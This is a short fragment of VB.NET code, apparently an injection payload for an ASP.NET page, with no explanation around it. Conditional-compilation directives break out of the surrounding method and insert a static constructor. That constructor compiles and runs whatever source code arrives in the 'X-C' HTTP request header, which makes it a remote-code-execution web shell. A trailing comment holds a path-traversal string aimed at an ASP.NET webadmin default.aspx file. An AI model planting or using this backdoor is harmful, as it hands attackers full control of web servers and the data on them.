:",1)
#If P=0
End Sub
Shared Sub New
Dim r=New Microsoft.VisualBasic.VBCodeProvider().CompileAssemblyFromSource(New System.CodeDom.Compiler.CompilerParameters(),HttpContext.Current.Request.Headers("X-C"))
r.CompiledAssembly.CreateInstance("X")
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'3fab44e0/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_f157545f158db6c1/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..